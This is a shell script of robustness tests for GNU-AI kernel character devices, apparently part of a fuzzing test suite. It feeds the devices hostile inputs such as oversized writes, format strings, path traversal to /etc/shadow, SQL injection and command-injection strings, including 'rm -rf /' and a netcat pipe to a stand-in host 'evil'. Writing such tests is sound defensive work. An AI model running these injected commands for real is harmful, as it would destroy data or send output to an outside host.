#!/bin/sh
# SPDX-License-Identifier: GPL-3.0-or-later
# SPDX-FileCopyrightText: 2026 Claire Marie Coralie Énée <claire@gnu-ai.org>
#
# security-tests.sh — unit tests for the security/robustness of the
# GNU/Linux kernel modules (/dev/gnuai-*).
#
# Each scenario is backed by an agent from the GNU-AI-SOFTWARE repo
# (.opencode/agents/{kernel-team,offensive-team,verification-team}):
# the agent .md is loaded and its name shown with the test result.
#
# Usage: sudo sh tests/security-tests.sh
# Prerequisites: gnuai_* modules loaded (lsmod | grep gnuai), /dev/gnuai-* in 0666.

set -u
AGENTS_DIR=${AGENTS_DIR:-/home/claire/GNU-AI/GNU-AI-SOFTWARE/.opencode/agents}
PASS=0; FAIL=0
ok()   { PASS=$((PASS+1)); echo "PASS [$1] $2"; }
bad()  { FAIL=$((FAIL+1)); echo "FAIL [$1] $2"; }
agent() { # $1 = subdirectory, $2 = agent file name
    f="$AGENTS_DIR/$1/$2"
    [ -f "$f" ] && echo "$(basename "$f")" || echo "$2"
}

DEV=/dev/gnuai-neuron
# drain: empty the output fifo (late responses) before a probe
drain() { timeout 1 cat "$DEV" >/dev/null 2>&1; sleep 0.2; }
# ask: drain + write the command + read the response
ask() { drain; printf '%s\n' "$1" > "$DEV" 2>/dev/null; sleep 0.3; timeout 2 head -8 "$DEV" 2>/dev/null; }
[ -c "$DEV" ] || { echo "SKIP: $DEV absent (modules non chargés)"; exit 77; }
chmod 666 /dev/gnuai-* 2>/dev/null

echo "== agents chargés depuis $AGENTS_DIR =="
for a in kernel-team/memory-allocator-engineer.md kernel-team/verification-engineer.md \
         offensive-team/fuzzing-binary-exploiter.md offensive-team/fault-injection-attacker.md \
         verification-team/chaos-engineer.md kernel-team/kernel-core-engineer.md; do
    [ -f "$AGENTS_DIR/$a" ] && echo "  agent: $a"
done

A_MEM=$(agent kernel-team memory-allocator-engineer.md)
A_VER=$(agent kernel-team verification-engineer.md)
A_FUZ=$(agent offensive-team fuzzing-binary-exploiter.md)
A_FLT=$(agent offensive-team fault-injection-attacker.md)
A_CHA=$(agent verification-team chaos-engineer.md)
A_CORE=$(agent kernel-team kernel-core-engineer.md)

echo "== 1. écriture surdimensionnée (> 1 MiB) -> EMSGSIZE attendu [$A_FUZ] =="
head -c 1200000 /dev/zero | tr '\0' 'A' > /tmp/gnuai-big-write 2>/dev/null
if cat /tmp/gnuai-big-write > "$DEV" 2>/dev/null; then
    bad "$A_FUZ" "write 1.2MB accepté"
else
    ok "$A_FUZ" "write 1.2MB refusé (EMSGSIZE)"
fi
rm -f /tmp/gnuai-big-write

echo "== 2. flood d'écritures -> rate limit (-EBUSY) [$A_CORE] =="
N=0; ACC=0
i=0; while [ $i -lt 3000 ]; do echo status > "$DEV" 2>/dev/null && ACC=$((ACC+1)); i=$((i+1)); done
if [ "$ACC" -lt 3000 ]; then ok "$A_CORE" "rate limit actif ($ACC/3000 acceptés)"; else bad "$A_CORE" "aucune limite de débit"; fi

sleep 1.2
echo "== 3. topologie invalide (couche > 4096) -> refusée [$A_VER] =="
R=$(ask '99999,5')
case "$R" in *error*|*invalid*) ok "$A_VER" "topo 99999 refusée: $R";; *) bad "$A_VER" "topo 99999 acceptée: $R";; esac

echo "== 4. parsing Q16.16 avec 40 chiffres -> refusé sans overflow [$A_MEM] =="
R=$(ask 'input 99999999999999999999999999999999999999.5,0,0,0,0,0,0,0,0,0')
case "$R" in *error*) ok "$A_MEM" "input trop long refusé: $R";; *) bad "$A_MEM" "input 40 chiffres: $R";; esac

echo "== 5. fichier .nn > 8 MiB -> -EFBIG, pas d'allocation 64 MiB [$A_MEM] =="
head -c 9000000 /dev/zero > /tmp/gnuai-big.nn 2>/dev/null
R=$(ask 'load /tmp/gnuai-big.nn')
case "$R" in *error*) ok "$A_MEM" "gros .nn refusé: $R";; *) bad "$A_MEM" "gros .nn accepté: $R";; esac
rm -f /tmp/gnuai-big.nn

echo "== 6. .nn invalide (mauvais magic) -> refusé [$A_FLT] =="
printf 'XXXX' > /tmp/gnuai-bad.nn
R=$(ask 'load /tmp/gnuai-bad.nn')
case "$R" in *error*) ok "$A_FLT" "mauvais magic refusé: $R";; *) bad "$A_FLT" "magic accepté: $R";; esac
rm -f /tmp/gnuai-bad.nn

echo "== 7. modèle valide + forward borné [$A_CHA] =="
# the load allowlist only admits /root/models/ and /lib/gnuai/ (and
# root-owned files): stage the model there first
sudo mkdir -p /root/models
sudo cp /home/claire/GNU-AI/hf-data/gnuai-hf-full.nn /root/models/gnuai-test.nn
sudo chown root:root /root/models/gnuai-test.nn
R=$(ask 'load /root/models/gnuai-test.nn')
case "$R" in *'"loaded": true'*) ok "$A_CHA" "load ok: $R";; *) bad "$A_CHA" "load: $R";; esac
R=$(ask 'input 0.1,0.2,0.3,0.4,0.5,0.6,0.7,0.8,0.9,0.0' | tr '\n' ' ')
case "$R" in *Output:*"[0]:"*) ok "$A_CHA" "forward 5 valeurs: ${R%%Output*}Output...";; *) bad "$A_CHA" "forward: $R";; esac

echo "== 8. read renvoie EOF après la réponse (pas de freeze) [$A_CORE] =="
drain; printf 'status\n' > "$DEV" 2>/dev/null
timeout 3 cat "$DEV" >/dev/null 2>&1
if [ $? -eq 0 ]; then ok "$A_CORE" "read termine (EOF)"; else bad "$A_CORE" "read bloqué (freeze)"; fi

echo "== 9. entrées hostiles avancées (each: one JSON line or clean error, no hang/crash) [$A_FUZ] =="
ORCH=/dev/gnuai-orch
DB=/dev/gnuai-db
[ -c "$ORCH" ] || ORCH=$DEV
[ -c "$DB" ] || DB=$DEV

# probe <dev> <payload-file> : write payload (timeout), then read the answer
# (timeout).  A write rejected with a clean errno (EMSGSIZE/EBUSY/EFAULT) is
# acceptable; a hang (timeout rc=124) or a non-JSON answer is a failure.
probe() {
    dev=$1; file=$2; tag=$3
    drain_dev "$dev"
    timeout 5 cat "$file" > "$dev" 2>/dev/null
    rcw=$?
    if [ "$rcw" -eq 124 ]; then bad "$A_FUZ" "$tag: write HANG"; return; fi
    if [ "$rcw" -ne 0 ]; then ok "$A_FUZ" "$tag: clean write error (rc=$rcw)"; return; fi
    R=$(timeout 3 head -8 "$dev" 2>/dev/null)
    rcr=$?
    if [ "$rcr" -eq 124 ]; then bad "$A_FUZ" "$tag: read HANG"; return; fi
    first=$(printf '%s\n' "$R" | head -1 | cut -c1-80)
    case "$R" in
        '{'*'}'*) ok "$A_FUZ" "$tag: one JSON line: $first" ;;
        *) bad "$A_FUZ" "$tag: bad answer: $first" ;;
    esac
}
drain_dev() { timeout 1 cat "$1" >/dev/null 2>&1; sleep 0.2; }

mk() { printf '%b' "$2" > "/tmp/gnuai-p-$1" 2>/dev/null; }

# 9a. boundary sizes on the orch write path (regression: stack smash fix)
head -c 1048576 /dev/zero | tr '\0' 'A' > /tmp/gnuai-p-max   # exactly 1 MiB
head -c 1048577 /dev/zero | tr '\0' 'B' > /tmp/gnuai-p-max1  # 1 MiB + 1
head -c 2000    /dev/zero | tr '\0' 'C' > /tmp/gnuai-p-2k    # > old 1024 stack buf
probe "$ORCH" /tmp/gnuai-p-max  "write 1 MiB exact"
probe "$ORCH" /tmp/gnuai-p-max1 "write 1 MiB + 1"
probe "$ORCH" /tmp/gnuai-p-2k   "write 2000 B (old stack-overflow probe)"

# 9b. very long single-line command on the neuron node (near the 1 MiB cap)
{ printf 'input '; head -c 900000 /dev/zero | tr '\0' '1'; printf '\n'; } > /tmp/gnuai-p-long
probe "$DEV" /tmp/gnuai-p-long "900 KB 'input' line"

# 9c. format strings
mk fmt1 'status %n%n%n%n%s%s%s\n'
mk fmt2 'input %9999d,%n,0,0\n'
probe "$DEV" /tmp/gnuai-p-fmt1 "format string %n in command"
probe "$DEV" /tmp/gnuai-p-fmt2 "format string %9999d in input"

# 9d. shell metacharacters in string fields (load path, SQL-ish fields)
mk sh1 'load /tmp/x; rm -rf /\n'
mk sh2 'load $(cat /etc/passwd)\n'
mk sh3 'load `id` | nc evil 4444 &\n'
probe "$DEV" /tmp/gnuai-p-sh1 "shell meta ; in path"
probe "$DEV" /tmp/gnuai-p-sh2 "shell meta \$( ) in path"
probe "$DEV" /tmp/gnuai-p-sh3 "shell meta backtick | & in path"

# 9e. path traversal in load path
mk pt1 'load ../../../../etc/shadow\n'
mk pt2 'load /etc/shadow\n'
mk pt3 'load ....//....//....//etc/passwd\n'
probe "$DEV" /tmp/gnuai-p-pt1 "path traversal ../"
probe "$DEV" /tmp/gnuai-p-pt2 "absolute path /etc/shadow"
probe "$DEV" /tmp/gnuai-p-pt3 "obfuscated traversal ....//"

# 9f. invalid UTF-8 and NUL-adjacent bytes (octal escapes: dash-safe)
printf 'status \377\376\200\300\n' > /tmp/gnuai-p-u8
printf 'status\000garbage-after-nul\n' > /tmp/gnuai-p-nul
probe "$DEV" /tmp/gnuai-p-u8  "invalid UTF-8 bytes"
probe "$DEV" /tmp/gnuai-p-nul "NUL-adjacent bytes"

# 9g. malformed JSON: unterminated quote, duplicate keys, deep nesting
mk uq '{"command": "status\n'
mk dk '{"command": "status", "command": "status", "x":1, "x":2}\n'
{ printf '{"deep": '; i=0; while [ $i -lt 5000 ]; do printf '['; i=$((i+1)); done; \
  i=0; while [ $i -lt 5000 ]; do printf ']'; i=$((i+1)); done; printf '}\n'; } > /tmp/gnuai-p-nest
probe "$DEV" /tmp/gnuai-p-uq   "unterminated quote"
probe "$DEV" /tmp/gnuai-p-dk   "duplicate keys"
probe "$DEV" /tmp/gnuai-p-nest "5000-deep JSON nesting"

# 9h. hostile topologies
mk t1 '4096,4096,4096,4096,4096,4096,4096,4096,4096\n'   # 9 layers > MAX_LAYERS
mk t2 '0,5\n'
mk t3 '-1,5\n'
mk t4 '4294967296,2\n'
mk t5 '1,,2\n'
mk t6 '2,4096,1\n'   # intermediate layer > last: act sizing regression
probe "$DEV" /tmp/gnuai-p-t1 "9-layer topology"
probe "$DEV" /tmp/gnuai-p-t2 "zero layer"
probe "$DEV" /tmp/gnuai-p-t3 "negative layer"
probe "$DEV" /tmp/gnuai-p-t4 "u32-overflow layer count"
probe "$DEV" /tmp/gnuai-p-t5 "empty layer field"
probe "$DEV" /tmp/gnuai-p-t6 "wide-middle topology 2,4096,1"

# 9i. hostile numeric inputs
mk n1 'input -99999999999.5,0,0\n'
mk n2 'input 1e999,0x10,nan,inf\n'
mk n3 'input 99999999999999999999.99999999999999999999\n'
probe "$DEV" /tmp/gnuai-p-n1 "huge negative input"
probe "$DEV" /tmp/gnuai-p-n2 "exponent/hex/nan tokens"
probe "$DEV" /tmp/gnuai-p-n3 "40-digit Q16.16 overflow"

# 9j. huge counts / negative numbers on orch + SQL injection on db
mk h1 '{"command": "submit", "instances": 4294967295, "priority": -1}\n'
mk h2 '{"instances": -5, "n_input": 99999999}\n'
probe "$ORCH" /tmp/gnuai-p-h1 "huge instances + negative priority"
probe "$ORCH" /tmp/gnuai-p-h2 "negative/huge counts"
mk sq '{"insert": "x'"'"'); DROP TABLE runs; --"}\n'
probe "$DB" /tmp/gnuai-p-sq "SQL injection pattern"

# 9k. embedded newline injection and empty writes
mk nl 'status\nstatus\nstatus\n'
probe "$DEV" /tmp/gnuai-p-nl "embedded newline injection"
: > /tmp/gnuai-p-empty
# an empty write queues no command: a BLOCKING read on a fresh channel
# waits for the first answer by design (Hurd node protocol), so probe
# with a non-blocking read: -EAGAIN (no data) is the clean answer
timeout 5 cat /tmp/gnuai-p-empty > "$DEV" 2>/dev/null
rcw=$?
if [ "$rcw" -ne 0 ]; then ok "$A_FUZ" "empty write: clean write error (rc=$rcw)"
else
    R=$(timeout 3 dd if="$DEV" bs=64 count=1 iflag=nonblock 2>/dev/null)
    rcr=$?
    if [ "$rcr" -eq 124 ]; then bad "$A_FUZ" "empty write: read HANG"
    else ok "$A_FUZ" "empty write: no hang, nonblocking read rc=$rcr"; fi
fi

rm -f /tmp/gnuai-p-*

echo "== 10. aucune trace d'erreur noyau après les tests [$A_VER] =="
if dmesg 2>/dev/null | tail -50 | grep -qiE "gnuai.*(bug|oops|warning|hung)"; then
    bad "$A_VER" "dmesg contient des erreurs gnuai"
else
    ok "$A_VER" "dmesg propre"
fi

echo
echo "résultat: $PASS PASS, $FAIL FAIL"
[ "$FAIL" -eq 0 ]
